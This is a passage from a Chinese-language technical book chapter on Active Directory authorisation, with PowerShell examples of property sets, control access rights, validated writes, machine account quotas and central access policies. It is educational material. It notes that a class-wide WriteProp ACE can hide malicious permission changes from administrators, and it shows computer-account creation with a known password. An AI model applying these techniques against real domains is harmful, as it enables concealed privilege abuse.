-Access WriteProp -ObjectType $attr.SchemaId
❸ PS> Get-NtGrantedAccess $sd -ObjectType $attr
ReadProp, WriteProp

❹ PS> $pwd = Get-DsSchemaAttribute -Name "pwdLastSet"
PS> Get-NtGrantedAccess $sd -ObjectType $pwd
ReadProp
```


*代码清单 11-26：测试 ReadProp 和 WriteProp 访问权限*

我们首先创建一个新的安全描述符，其中包含一个授予 ReadProp 访问权限的 Allowed ACE，而不指定对象类型 ❶。然后，我们添加一个 ACE，仅授予对 accountExpires 属性的 WriteProp 访问权限 ❷。

接下来，我们执行一次访问检查，将属性的架构标识符指定为对象类型❸，结果获得了ReadProp和WriteProp两种访问权限。然而，如果我们使用不同的属性类型❹运行访问检查，则仅获得通用的ReadProp访问权限。

请注意，安全描述符中可能包含拒绝（Denied）ACE，以阻止对特定属性的读取或写入，即使另一个ACE允许对所有属性的读取或写入。例如，如果拒绝ACE阻止了此处查询的pwdLastSet属性的读取，那么即使ReadProp访问权限也不会获得。目录服务器必须确保为要检查的属性指定精确的对象类型。

> 注意
>
> *即使访问检查表明某个属性可以被读取或写入，目录服务器也不一定必须遵循该决定。目录中包含几个普通用户无法读取或写入的属性。例如，他们无法读取或写入用户密码，这些密码存储在仅系统有权访问的unicodePwd属性中。无论怎样配置安全描述符，都不应改变此行为（尽管存在一种单独的机制允许用户写入密码；我们将在稍后的“控制访问权限”一节中回到这一点）。另请注意，普通用户无法修改任何标记为仅系统（system-only）的属性，这由架构中的systemOnly属性指示。*

#### 检查多个属性

为了避免您向目录服务器发送多个请求，LDAP支持在单个请求中读取和写入多个属性。然而，如果在确定您可以读取或写入什么之前，要求对每个属性的架构标识符进行访问检查，代价会很高。

正如我在第7章中所述，访问检查过程允许您构建一个对象类型树，以便在单次检查中验证多个属性。该树列出每个对象类型及其将获得的访问权限，使目录服务器能够快速确定是否应批准请求。代码清单 11-27展示了如何在访问检查中使用对象类型树。它扩展了代码清单 11-26中的命令。




```
❶ PS> $user = Get-DsSchemaClass -Name "user"
PS> $obj_tree = New-ObjectTypeTree $user
PS> Add-ObjectTypeTree -Tree $obj_tree $attr
PS> Add-ObjectTypeTree -Tree $obj_tree $pwd

❷ PS> Get-NtGrantedAccess $sd -ObjectType $obj_tree -ResultList -PassResult |
Format-Table Status, SpecificGrantedAccess, Name
        Status SpecificGrantedAccess Name
        ------ --------------------- ----
STATUS_SUCCESS              ReadProp user
STATUS_SUCCESS   ReadProp, WriteProp accountExpires
STATUS_SUCCESS              ReadProp pwdLastSet

❸ PS> Get-NtGrantedAccess $sd -ObjectType $obj_tree -ResultList -PassResult
-Access WriteProp | Format-Table Status, SpecificGrantedAccess, Name
              Status SpecificGrantedAccess Name
              ------ --------------------- ----
STATUS_ACCESS_DENIED                  None user
      STATUS_SUCCESS             WriteProp accountExpires
STATUS_ACCESS_DENIED                  None pwdLastSet
```


*代码清单 11-27：使用对象类型树检查多个属性*

我们首先获取用户架构类❶，并使用它构建树，将类的架构标识符设置为树的根。然后，我们使用Add-ObjectTypeTree命令将我们要检查的两个属性accountExpires和pwdLastSet作为叶节点添加到根节点。图11-4显示了最终树的结构。



![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/Figure11-4.webp)

图11-4：用户对象及其accountExpires和pwdLastSet属性的对象类型树

接下来，我们将树传递给Get-NtGrantedAccess❷，确保指定要获取所有结果的列表，而不是单个授予的访问值。结果显示，只有accountExpires属性获得了ReadProp和WriteProp访问权限，而用户对象和pwdLastSet属性仅获得了ReadProp访问权限。

通常，Active Directory服务器会指定要检查的显式访问权限，而不是简单地请求最大授予的访问权限。我们可以通过将Access参数设置为WriteProp并检查结果行为来测试这一点❸。结果显示，用户对象及其pwdLastSet属性被拒绝访问，但accountExpires属性获得了WriteProp访问权限。

对象类在树中被指定这一事实导致了一个有趣的行为，如代码清单 11-28所示。




```
PS> Add-NtSecurityDescriptorAce $sd -KnownSid World -Type AllowedObject
-Access WriteProp -ObjectType $user.SchemaId
PS> Get-NtGrantedAccess $sd -ObjectType $obj_tree -ResultList -PassResult |
Format-Table Status, SpecificGrantedAccess, Name
        Status SpecificGrantedAccess Name
        ------ --------------------- ----
STATUS_SUCCESS   ReadProp, WriteProp user
STATUS_SUCCESS   ReadProp, WriteProp accountExpires
STATUS_SUCCESS   ReadProp, WriteProp pwdLastSet
```


*代码清单 11-28：向架构类授予WriteProp访问权限*

如您所见，可以添加一个ACE，为指定对象类的所有属性授予访问权限。在这里，我们添加了一个授予WriteProp访问权限的ACE，并指定了用户类的架构标识符。当我们重复访问检查时，这次发现树中的所有属性都获得了WriteProp访问权限。

这种行为——授予对所有属性的访问权限——很可能是实现过程中涌现出的特性，而非有意为之的设计决策；Windows 用于修改目录对象安全描述符的用户界面无法理解该 ACE，并将其显示为不授予任何特定访问权限。攻击者可能利用此行为向管理员隐藏对安全描述符的恶意修改。

#### 分析属性集

如 代码清单 11-29 所示，一个对象类可以拥有许多属性——以用户类为例，如果包括其所有辅助类的属性，总计可达 428 个。

```
PS> (Get-DsSchemaClass user -Recurse -IncludeAuxiliary |
Sort-Object SchemaId -Unique |
Select-Object -ExpandProperty Attributes).Count
428
```

*代码清单 11-29：统计用户模式类别的属性数量*

如果您想为所有这些属性授予特定的访问权限，DACL 将迅速变得难以管理；ACL 甚至可能超出其允许的 64KB 空间限制。

为了部分解决此问题，Active Directory 配置可以定义任意的*属性集*，将多个属性分组到一个 GUID 下。然后，它可以在 ACE 中使用此标识符作为对象类型，一次性授予或拒绝一组属性的访问权限。属性集只是*扩展权限*的一种类型，它允许管理员向目录添加额外的访问权限。我们将在后续章节中介绍另外两种：控制访问权限和验证写入访问权限。代码清单 11-30 展示了如何获取当前目录中的所有扩展权限。

```
PS> $config_dn = (Get-ADRootDSE).configurationNamingContext
PS> $extended_dn = "CN=Extended-Rights,$config_dn"
PS> Get-ADObject -SearchBase $extended_dn -SearchScope OneLevel -Filter *
-Properties * | Group-Object {
   Get-NtAccessMask $_.validAccesses -AsSpecificAccess DirectoryService
}
Count Name                      Group
----- ----                      -----
   60 ControlAccess             {CN=Add-GUID,CN=Extended-Rights,...}
   15 ReadProp, WriteProp       {CN=DNS-Host-Name-Attributes,...}
    6 Self                      {CN=DS-Validated-Write-Computer,...}
```

*代码清单 11-30：获取扩展权限并按 validAccesses 属性分组*

对象可以在其 `validAccesses` 属性中指定特定类型的扩展权限，该属性存储一个表示目录对象访问权限的整数。我们使用 `Get-NtAccessMask` PowerShell 命令将该属性转换为访问权限枚举。如果 `validAccesses` 属性（以及 Name 列中的值）设置为 `ReadProp` 和 `WriteProp`，则该扩展权限是一个属性集。

为了简化对扩展权限和属性集的分析，NtObjectManager 模块实现了 `Get-DsExtendedRight` PowerShell 命令，如 代码清单 11-31 所示。

```
❶ PS> $attr = Get-DsSchemaAttribute -Name "accountExpires"
PS> $prop_set = Get-DsExtendedRight -Attribute $attr
PS> $prop_set
Name                             RightsId
----                      --------
❷ User-Account-Restrictions 4c164200-20c0-11d0-a768-00aa006e0529

❸ PS> $prop_set.AppliesTo  | Select-Object Name
Name
----
msDS-GroupManagedServiceAccount
inetOrgPerson
msDS-ManagedServiceAccount
computer
user

❹ PS> $user = Get-DsSchemaClass user
PS> Get-DsExtendedRight -SchemaClass $user
Name                           RightsId
----                           --------
Allowed-To-Authenticate        68b1d179-0d15-4d4f-ab71-46152e79a7bc
Email-Information              e45795b2-9455-11d1-aebd-0000f80367c1
General-Information            59ba2f42-79a2-11d0-9020-00c04fc2d3cf
--snip--
```

*代码清单 11-31：获取属性的属性集及其可能的模式类别*

我们首先获取之前使用的 `accountExpires` 属性，并将其传递给 `Get-DsExtendedRight` 命令 ❶。如果该属性属于某个属性集，命令将返回扩展权限。此处，输出将该属性列为 `User-Account-Restrictions` 属性集的一部分 ❷。

`RightsId` 列提供了在 ACE 中用于允许或拒绝对象类型访问的 GUID。您可以在模式属性的 `attributeSecurityGUID` 属性中找到此 GUID。每个属性集还有一个允许包含它的模式类别列表 ❸。这使目录服务器能够知道在执行访问检查时需要构建的对象类型树。

最后，我们执行反向操作；查找适用于特定模式类别（用户）的所有属性集 ❹。

代码清单 11-32 演示了在访问检查中使用属性集。

```
❶ PS> $sd = New-NtSecurityDescriptor -Type DirectoryService
-Owner "SY" -Group "SY"
PS> Add-NtSecurityDescriptorAce $sd -KnownSid World -Type AllowedObject
-Access ReadProp -ObjectType $prop_set.RightsId
❷ PS> Add-NtSecurityDescriptorAce $sd -KnownSid World -Type AllowedObject
-Access WriteProp -ObjectType $attr.SchemaId
❸ PS> $obj_tree = New-ObjectTypeTree -SchemaObject $user
PS> Add-ObjectTypeTree -Tree $obj_tree -SchemaObject $prop_set
❹ PS> Get-NtGrantedAccess $sd -ObjectType $prop_set -ResultList -PassResult |
Format-Table SpecificGrantedAccess, Name
SpecificGrantedAccess Name
--------------------- ----
             ReadProp user
             ReadProp User-Account-Restrictions
  ReadProp, WriteProp accountExpires
             ReadProp msDS-AllowedToActOnBehalfOfOtherIdentity
             ReadProp msDS-User-Account-Control-Computed
             ReadProp msDS-UserPasswordExpiryTimeComputed
             ReadProp pwdLastSet
             ReadProp userAccountControl
             ReadProp userParameters
```

*代码清单 11-32：使用属性集执行访问检查*

我们构建一个新的安全描述符来执行检查 ❶，并基于属性集标识符授予 `ReadProp` 访问权限。我们还使用 代码清单 11-31 中定义的 `attr` 变量，授予该集合内 `accountExpires` 属性的 `WriteProp` 访问权限 ❷。

接下来，我们需要构建对象类型树 ❸。与之前一样，树的根是对象类。然后，我们将属性集添加为树的子节点，生成如图 图 11-5 所示的对象类型树。

![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/Figure11-5.webp)

图 11-5: 属性集对象类型树

此对象类型树包含第 1 层的属性集以及第 2 层集合中每个属性的条目。这种树结构允许我们基于属性集标识符或单个属性授予访问权限。

请注意，目录服务器对单个属性的检查方式略有不同；它总是尽可能使用属性集，但如果某个属性不在属性集中，它会使用一个名为 `PROPSET_GUID_DEFAULT` 的虚拟 GUID 作为占位符。您可能会在审计日志条目中看到这个 GUID，尽管配置的扩展权限并未指定它。

我们将对象类型树和安全描述符传递给访问检查 ❹，由于我们授予了属性集 `ReadProp` 访问权限，集合中的所有属性至少获得此级别的访问权限。因为我们明确授予了 `accountExpires` 属性 `WriteProp` 访问权限，它也会获得此访问权限。

如您所见，如果安全描述符授予了集合中每个属性 `WriteProp` 访问权限，该访问权限会传播到级别 1 的属性集节点。因此，如果服务器仅检查属性集的已授予访问权限，那么无论安全描述符是直接使用属性集标识符授予访问权限，还是授予集合中每个单独属性的访问权限，结果都无关紧要。

最后要强调的一点是，当我们为属性集中的属性添加拒绝 ACE 时会发生什么。代码清单 11-33 显示了一个示例。




```
❶ PS> $pwd = Get-DsSchemaAttribute -Name "pwdLastSet"
PS> Add-NtSecurityDescriptorAce $sd -KnownSid World -Type DeniedObject
-Access ReadProp -ObjectType $pwd.SchemaId
❷ PS> Edit-NtSecurityDescriptor $sd -CanonicalizeDacl
PS> Get-NtGrantedAccess $sd -ObjectType $obj_tree -ResultList -PassResult |
Format-Table SpecificGrantedAccess, Name
SpecificGrantedAccess Name
--------------------- ----
               ❸ None user
                 None User-Account-Restrictions
  ReadProp, WriteProp accountExpires
             ReadProp msDS-AllowedToActOnBehalfOfOtherIdentity
             ReadProp msDS-User-Account-Control-Computed
             ReadProp msDS-UserPasswordExpiryTimeComputed
                 None pwdLastSet
             ReadProp userAccountControl
             ReadProp userParameters
```


*代码清单 11-33：拒绝属性集中某个属性的访问权限*

在此列表中，我们为 `pwdLastSet` 属性包含了一个拒绝 ACE，以限制 `ReadProp` 访问权限 ❶。添加 ACE 后，本例对 DACL 进行规范化 ❷，使显式拒绝规则位于相关显式允许规则之前。若将拒绝 ACE 排在后面，先前的允许规则可能已经满足相关请求，因此结果可能不同；并非访问检查无条件忽略所有非规范排列的 ACE。

当我们运行访问检查时，可以看到拒绝 ACE 已从 `pwdLastSet` 属性中移除了 `ReadProp` 访问权限，然后将该更改传播到属性集和用户类，也移除了它们的访问权限 ❸。集合中的所有其他属性保留其 `ReadProp` 访问权限。这种行为是合理的：如果属性集中的某个属性被拒绝访问，那么整个属性集就不会获得 `ReadProp` 访问权限。

如果使用属性集标识符用于拒绝对象 ACE，则集合中的所有属性都将失败 `ReadProp` 访问权限。但是，`accountExpires` 仍会获得 `WriteProp` 访问权限，因为它有一个单独的 ACE 授予该权限。

Active Directory 服务器管理员可以向配置中添加自己的属性集，以将此功能扩展到常用属性；这降低了对象安全描述符的复杂性。

#### 检查控制访问权限

这里的控制访问权（Control Access / Extended Right）描述超出普通属性读写等类别的特定操作，不一定对应某个属性。应区分承载定义信息的 controlAccessRight 对象与实际操作中服务器检查的访问权。代码清单 11-34 展示部分相关定义。




```
PS> Get-DsExtendedRight | Where-Object {
    $_.IsControl -and $_.Name -match "password"
} | Select-Object Name, RightsId
Name                               RightsId
----                               --------
User-Force-Change-Password         00299570-246d-11d0-a768-00aa006e0529
Unexpire-Password                  ccc2dc7d-a6ad-4a7a-8846-c04e3cc53501
Update-Password-Not-Required-Bit   280f369c-67c7-438e-ae98-1d46f3c6f541
User-Change-Password               ab721a53-1e2f-11d0-9819-00aa0040529b
```


*代码清单 11-34：列出名称中包含 password 的控制访问权限*

使用 `IsControl` 属性，我们过滤输出，使其仅包含名称中包含 password 的控制访问权限。如果扩展权限上的 `validAccesses` 属性设置为 `ControlAccess`，则 `IsControl` 属性为 true。结果包括两个常用的控制访问权限：`User-Change-Password` 和 `User-Force-Change-Password`，它们允许用户修改其用户对象的 `unicodePwd` 只写属性。我们无法使用 `WriteProp` 访问权限授予此能力。 需要注意，`controlAccessRight` 对象主要为管理工具提供名称、GUID 和适用对象类等目录元数据；实际访问检查使用 ACE 中的 `ControlAccess` 位及 `ObjectType` GUID。如果 ACE 没有 `ObjectType` GUID，它控制该对象关联的所有控制访问权，而不只限于某一个 `rightsGuid`。这些元数据对象有助于管理员识别和配置权利，但并不是服务器执行每一次控制访问检查时都必须存在的授权记录。

这两个权限之间的区别在于，`User-Change-Password` 要求用户在修改操作中发送其旧密码，而 `User-Force-Change-Password` 则无需旧密码即可工作。这些对应于我们在 第 10 章 中讨论的 SAM 用户访问权限 `ChangePassword` 和 `ForcePasswordChange`，并具有相同的目的。

为了举例说明目录服务器如何检查控制访问权限，假设用户想要更改另一个用户的密码。代码清单 11-35 显示了服务器如何实现允许更改操作的访问检查。




```
❶ PS> $sd = New-NtSecurityDescriptor -Type DirectoryService -Owner "SY" 
-Group "SY"
PS> $right = Get-DsExtendedRight -Name 'User-Change-Password'
PS> Add-NtSecurityDescriptorAce $sd -KnownSid World -Type AllowedObject
-Access ControlAccess -ObjectType $right.RightsId
❷ PS> $user = Get-DsSchemaClass user
PS> $obj_tree = New-ObjectTypeTree -SchemaObject $user
PS> Add-ObjectTypeTree -Tree $obj_tree -SchemaObject $right
❸ PS> $force = Get-DsExtendedRight -Name 'User-Force-Change-Password'
PS> Add-ObjectTypeTree -Tree $obj_tree -SchemaObject $force
❹ PS> Get-NtGrantedAccess $sd -ObjectType $obj_tree -ResultList -PassResult |
Format-Table Status, SpecificGrantedAccess, Name
              Status SpecificGrantedAccess Name
              ------ --------------------- ----
STATUS_ACCESS_DENIED                  None user
      STATUS_SUCCESS         ControlAccess User-Change-Password
STATUS_ACCESS_DENIED                  None User-Force-Change-Password
```


*代码清单 11-35：检查 User-Change-Password 控制访问权限*

首先，我们创建一个新的安全描述符，获取控制访问权限，并向安全描述符中添加一个ACE，授予User-Change-Password控制访问权限❶。接下来，我们查询用户模式类，并使用它构建对象类型树❷。我们需要对象类作为根节点，但将控制访问权限作为其直接子节点。我们还会查询User-Force-Change-Password控制访问权限，并将其添加到树中❸。如果用户获得此权限，服务器将允许他们强制更改密码，即使他们无法提供当前设置的密码。

然后，我们执行对象类型访问检查❹，并看到这个示例安全描述符为 `User-Change-Password` 对应的 GUID 授予了 `ControlAccess`。这里的 `Get-NtGrantedAccess` / 对象类型树用于展示 ACE 中 GUID 与访问掩码的关系；它是教学模型，不应被理解为 AD DS 在执行密码修改时只调用一次通用 `NtAccessCheckByType`。实际目录操作会按 MS-ADTS 的控制访问权检查规则，针对请求的具体控制访问权 GUID 进行判断，然后再执行该操作自身的约束。

与其他类型的访问一样，安全描述符可以通过对象 ACE 授予 `ControlAccess`。在 AD DS 中，ACE 若没有 `ObjectType` GUID，则表示授予或拒绝该对象关联的所有控制访问操作；若有 GUID，则只针对对应的控制访问权。`controlAccessRight` 对象主要供管理工具识别这些 GUID 和适用对象类，并不是执行授权检查所必需的对象。管理员也可以定义新的控制访问权 GUID，但只有知道并实际检查该 GUID 的服务或应用程序，才会把它作为具体操作的授权条件。参见 [MS-ADTS：Checking Control Access Right-Based Access](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/d7e4cf8d-a771-486d-ba8e-6c83e4c6b1b2)。

#### 分析写入验证访问权限

最后讨论验证写入（Validated Write）。它与扩展权利、属性集一样可以通过 `controlAccessRight` 对象表达相关定义，但验证写入使用 `Self`（`RIGHT_DS_WRITE_PROPERTY_EXTENDED`）访问掩码。该操作还要求目录服务器实施额外的语义验证；创建自定义权利定义并不会让服务器自动实现新的验证逻辑。ACE 中的 `ObjectType` GUID 用于指定某一项验证写入；如果没有该 GUID，则该 ACE 控制对象关联的所有验证写入权利。代码清单 11-36 通过 `IsValidatedWrite` 属性列出相应定义。




```
PS> Get-DsExtendedRight | Where-Object IsValidatedWrite
Name                                     RightsId
----                                     --------
Validated-MS-DS-Behavior-Version         d31a8757-2447-4545-8081-3bb610cacbf2
Self-Membership                          bf9679c0-0de6-11d0-a285-00aa003049e2
Validated-MS-DS-Additional-DNS-Host-Name 80863791-dbe9-4eb8-837e-7f0ab55d9ac7
Validated-SPN                            f3a64788-5306-11d1-a9c5-0000f80367c1
DS-Validated-Write-Computer              9b026da6-0d3c-465c-8bee-5199d7165cba
```


*代码清单 11-36：列出写入验证访问权限*

写入验证访问权限授予用户写入对象特定属性的能力，服务器在写入前验证属性的新值。例如，如果用户想要向组对象添加新成员，他们需要对`member`属性具有WriteProp访问权限，该属性包含该组所有成员用户和组的可分辨名称列表。获得WriteProp访问权限将允许用户修改成员列表，添加或删除用户或组对象。然而，没有该访问权限的用户可能仍然能够添加或删除自己的用户账户名，如果他们获得组对象上Self-Membership写入验证访问权限的Self访问权限。虽然此操作仍会修改`member`属性，但服务器会确保添加或删除的值对应于调用用户的可分辨名称，并拒绝任何其他修改。

访问权限的名称`Self`可能源于其作为自我组成员资格机制的使用。随着时间的推移，其用途已扩展到涵盖一些其他属性。微软的Active Directory技术规范（*MS-ADTS*，可在线获取）将其称为`RIGHT_DS_WRITE_PROPERTY_EXTENDED`，这是一个稍微更好的描述。

写入验证使用独立的 AD DS 授权规则，而不是把它简单等同于控制访问权检查。服务器针对请求的验证写入 GUID 检查 `Self`（`RIGHT_DS_WRITE_PROPERTY_EXTENDED`）访问位；如果 ACE 没有 `ObjectType` GUID，则该 ACE 覆盖对象关联的所有验证写入权利。即使访问检查授予了相应 Self 权限，目录服务器仍必须执行该验证写入定义的额外值检查，例如确认新增的组成员确实是请求者自身。参见 [MS-ADTS：Checking Validated Write-Based Access](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/aa2c17ed-7a7e-45f8-83b6-0682b9d95e25)。

Windows 支持的验证写入权利及其验证逻辑是预定义的，应用程序开发者不能像定义自定义 Control Access Right 那样扩展这份列表。`Extended-Rights` 容器中的 `controlAccessRight` 对象只是为管理工具提供名称、GUID 和适用对象类等元数据；即使目录中出现一个自定义对象并把 `validAccesses` 标记为 `Self`，也不会为目录服务器增加相应的值验证代码。要引入新的验证写入语义，必须由目录服务实现本身提供对应的验证逻辑。参见 [MS-ADTS：Validated Writes](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/20504d60-43ec-458f-bc7a-754eb64446df) 和 [Microsoft：Control Access Rights](https://learn.microsoft.com/en-us/windows/win32/ad/control-access-rights)。

#### 访问SELF SID

在第7章中讨论对象类型访问检查时，我还提到了一个主体SID，您可以在ACE中指定它来替换*SELF* SID。Active Directory使用*SELF* SID根据请求用户是否为“自我”来授予资源访问权限。它从对象的`objectSID`属性中提取用作此主体SID的SID，该属性用于存储用户或计算机账户的SID以及组SID。

例如，如果你想修改目录中的用户对象，服务器会查找该对象的安全描述符，并查询对象的`objectSID`属性。如果该属性存在于对象中，访问检查将使用该值作为主体SID，并结合安全描述符进行验证。如果属性不存在，则不会设置主体SID，任何带有`*SELF*` SID的ACE都不会被评估。代码清单 11-37展示了如何提取`objectSID`属性。

```
PS> $computer = Get-ADComputer -Identity $env:COMPUTERNAME
PS> $computer.SID.ToString()
S-1-5-21-1195776225-522706947-2538775957-1104

PS> Get-DsObjectSid -DistinguishedName $computer.DistinguishedName
Name              Sid
----              ---
MINERAL\GRAPHITE$ S-1-5-21-1195776225-522706947-2538775957-1104
```

*代码清单 11-37：获取计算机账户的objectSID*

访问该属性有多种方式。最简单的方法是使用`Get-ADComputer`、`Get-ADUser`或`Get-ADGroup`命令，这些命令会自动提取SID。在代码清单 11-37中，我们获取了当前计算机的SID。或者，如果你使用`Get-ADObject`，可以请求`objectSID`属性直接访问该属性。

你还可以使用NtObjectManager模块自带的命令：`Get-DsObjectSid`，该命令需要查询对象的完整可分辨名称。此命令的主要优势在于它返回一个`Sid`类，你可以直接在访问检查中使用，无需将值转换为正确格式。你可以将返回的SID传递给`Get-NtGrantedAccess`的`Principal`参数。我们将在本章末尾的示例中使用它。

#### 执行额外的安全检查

在大多数情况下，访问检查过程基于分配给对象的安全描述符授予对目录的访问权限，但也有几个例外。例如，目录支持`SeRestorePrivilege`和`SeTakeOwnershipPrivilege`等特权，用于更改安全描述符的组件。让我们讨论一些额外的非标准检查。

##### 将工作站添加到域

传统默认配置中的 Add workstations to domain 用户权利（SeMachineAccountPrivilege）允许适用的认证用户在受限制条件下创建用于域加入的计算机账户。具体行为还受到域配置、ms-DS-MachineAccountQuota、对象创建权限以及账户重用安全规则约束。创建计算机对象、成功加入域和获得对已有计算机对象的控制权限并不等价。

当用户尝试创建计算机对象时，目录服务器会检查调用者是否对目标对象具有`CreateChild`访问权限。如果没有，它会检查调用者是否具有`SeMachineAccountPrivilege`特权。如果具有，则允许创建操作。

然而，在后一种情况下，服务器限制了用户在创建时可以设置的属性。例如，`SeMachineAccountPrivilege`特权不允许用户设置任意的`NtSecurityDescriptor`属性；对象必须使用默认的安全描述符。用户允许设置的属性值（如用户名）也必须符合固定模式，并且安全描述符必须使用*Domain Admins* SID作为其所有者和组SID，从而限制用户在对象创建后对其的访问。

单个用户只能创建固定数量的计算机账户。默认情况下，目录根部的`ms-DS-MachineAccountQuota`属性将此限制设置为10。为了在创建新计算机对象时强制执行此限制，服务器会搜索所有现有的计算机对象，并检查它们的`mS-DS-CreatorSID`属性，该属性存储了创建对象的用户的SID。然后服务器计算调用者已添加的计算机数量，如果超过配额，则拒绝请求。但是，如果调用者具有`CreateChild`访问权限，则配额不适用。代码清单 11-38展示了如何查询这些值。

```
PS> $root_dn = (Get-ADRootDSE).defaultNamingContext
PS> $obj = Get-ADObject $root_dn -Properties 'ms-DS-MachineAccountQuota'
PS> $obj['ms-DS-MachineAccountQuota']
10

PS> Get-ADComputer -Filter * -Properties 'mS-DS-CreatorSID' | ForEach-Object {
    $creator = $_['mS-DS-CreatorSID']
    if ($creator.Count -gt 0) {
        $sid = Get-NtSid -Sddl $creator[0]
        Write-Host $_.Name, " - ", $sid.Name
    }
}
GRAPHITE - MINERAL\alice
TOPAZ - MINERAL\alice
PYRITE - MINERAL\bob
```

*代码清单 11-38：查询用于强制执行计算机账户创建配额的SID*

你可以使用`New-ADComputer`命令创建新的计算机账户，并指定所需属性。例如，代码清单 11-39创建了具有已知密码的计算机账户*DEMOCOMP*。

```
PS> $pwd = ConvertTo-SecureString -String "Passw0rd1!!!" -AsPlainText -Force
PS> $name = "DEMOCOMP"
PS> $dnsname = "$name.$((Get-ADDomain).DNSRoot)"
PS> New-ADComputer -Name $name -SAMAccountName "$name`$" -DNSHostName $dnsname
-ServicePrincipalNames "HOST/$name" -AccountPassword $pwd -Enabled $true
```

*代码清单 11-39：在域中创建新的计算机账户*

你还可以使用SAM远程服务创建账户，如代码清单 11-40所示。

```
PS> $sam = Connect-SamServer -ServerName PRIMARYDC
PS> $domain = Get-SamDomain -Server $sam -User
PS> $user = New-SamUser -Domain $domain -Name 'DEMOCOMP$' -AccountType 
Workstation
PS> $pwd = ConvertTo-SecureString -String "Passw0rd1!!!" -AsPlainText -Force
PS> $user.SetPassword($pwd, $false)
```

*代码清单 11-40：通过SAM远程服务在域中创建新计算机*

服务器通常在将计算机加入域时以这种方式创建账户。

##### 用户委派权限

在默认域配置中，*Administrators* 组在域控制器上获得一项特殊特权：SeEnableDelegationPrivilege 特权，该特权允许用户修改 Kerberos 委派设置。具体来说，它允许用户执行以下操作：

- 设置 TrustedForDelegation 用户账户控制标志。
- 设置 TrustedToAuthenticateForDelegation 用户账户控制标志。
- 修改用户或计算机对象的 msDS-AllowedToDelegateTo 属性。

我们将在第14章中更详细地讨论 Kerberos 委派以及这些设置的使用。

##### 受保护对象

目录的根域与整个林共享其域配置和架构，这意味着对其他域中用户的更改最终会复制到根域。但允许子域修改域配置或架构并不是一个好主意，因此服务器实现了一种保护对象免受直接修改、删除或移动的方法。

服务器并未将此保护存储为对象属性或 ACE，而是在安全描述符中将资源管理器控制标志设置为 1。技术规范将此位标志称为 SECURITY_PRIVATE_OBJECT。如果对象的安全描述符设置了此标志，并且对象位于架构或配置的命名上下文中，则除非用户的属主 SID 与执行修改的域控制器属于同一域，否则用户无法修改该对象。

例如，配置中的大多数对象由 *Enterprise Admins* 组（在根域中定义的 *通用* 组）拥有。因此，如果对象受保护，只有根域中的域控制器才能直接修改它。代码清单 11-41 包含一个简短脚本，通过检查资源管理器控制标志来搜索配置命名上下文中的受保护对象。据我所知，没有其他 Windows 功能使用这些资源管理器控制标志。




```
PS> $conf_nc = (Get-ADRootDSE).configurationNamingContext
PS> Get-ADObject -SearchBase $conf_nc -SearchScope Subtree -Filter * |
ForEach-Object {
    $sd = Get-Win32SecurityDescriptor -Name $_.DistinguishedName -Type Ds
    if ($sd.RmControl -eq 1) {
        $_.DistinguishedName
    }
}
```


*代码清单 11-41：查找受保护的配置对象*

在 Active Directory 服务器的默认安装中，代码清单 11-41 应输出无结果，因为目录不应有任何受保护对象。

这结束了我们对访问检查的讨论，尽管我们将在本章末尾的一个扩展工作示例中再次涉及它。接下来，我们将涵盖两个最后的 Active Directory 主题：用户和设备声明如何存储在目录中，以及组策略如何配置。

### 声明与中央访问策略

在前面的章节中，我们讨论了用户和设备声明、令牌如何将它们存储为安全属性，以及访问检查如何使用它们。声明对于实现中央访问策略尤为重要，正如我们在第7章中所讨论的那样。

域的Active Directory服务器存储声明和中央访问策略，并且每当用户进行身份验证或计算机同步其策略时，它都可以应用这些声明和策略。代码清单 11-42展示了如何使用`Get-ADClaimType` PowerShell命令查询Active Directory服务器以获取声明，该命令搜索`schema`类`msDS-ClaimType*`的对象。

```
PS> Get-ADClaimType -Filter {DisplayName -eq "Country"} |
Format-List ID, ValueType, SourceAttribute, AppliesToClasses
ID               : ad://ext/country
ValueType        : String
SourceAttribute  : CN=Text-Country,CN=Schema,CN=Configuration,...
AppliesToClasses : {CN=User,CN=Schema,CN=Configuration,...}
```

*代码清单 11-42：显示Country声明的属性*

在此示例中，我们发现管理员在设置域时配置了Country声明；它默认情况下不可用。此声明表示用户所在国家的名称。

我们仅展示了该对象的一些相关属性。第一个是声明的ID，用于令牌中的安全属性；在本例中，它是`ad://ext/country`。我们还显示了值的类型，用于确定要添加到令牌中的安全属性值；在本例中，它是一个字符串。

下一个属性是值的来源`schema`属性的可分辨名称。（声明可能从其他数据派生，例如用户智能卡上的值，但从`schema`属性获取声明是最简单的情况。）当用户进行身份验证时，令牌将根据其用户对象中的属性值构造声明；如果该属性未设置，则不会将声明添加到令牌中。管理员可以修改目录`schema`以添加新属性，从而派生自己的声明，例如用户的安全许可级别。

最后，我们显示了此声明适用的`schema`类列表。在本例中，列表中仅出现用户`schema`类。如果此列表包含计算机类的可分辨名称，则它将是设备声明，而不是用户声明，尽管声明可以同时适用于用户和计算机。

代码清单 11-43展示了如何显示目录中中央访问策略的属性。

```
PS> $policy = Get-ADCentralAccessPolicy -Identity "Secure Room Policy"
PS> $policy | Format-List PolicyID, Members
PolicyID : S-1-17-3260955821-1180564752-550833841-1617862776
Members  : {CN=Secure Rule,CN=Central Access Rules,CN=Claims...}

PS> $policy.Members | ForEach-Object {Get-ADCentralAccessRule -Identity $_} |
Format-List Name, ResourceCondition, CurrentAcl
Name              : Secure Rule
ResourceCondition : (@RESOURCE.EnableSecure == 1)
CurrentAcl        : D:(XA;;FA;;;WD;((@USER.ad://ext/clearance...
```

*代码清单 11-43：显示中央访问策略的属性*

管理员根据组策略配置将中央访问策略部署到域中的计算机和服务器。这允许他们选择性地将策略部署到域中特定的系统子集。但是，策略的配置存储在目录中。

该策略由两个组件组成：策略对象本身，由`msAuthz-CentralAccessPolicy` schema类表示；以及一个或多个中央访问规则，由`msAuthz-CentralAccessRule` schema类表示。

在代码清单 11-43中，我们首先使用`Get-ADCentralAccessPolicy` PowerShell命令查询名为Secure Room Policy的特定中央访问策略。从策略中，我们可以提取策略SID，用于将策略应用于资源，以及每个成员规则的可分辨名称列表。

> 注意
>
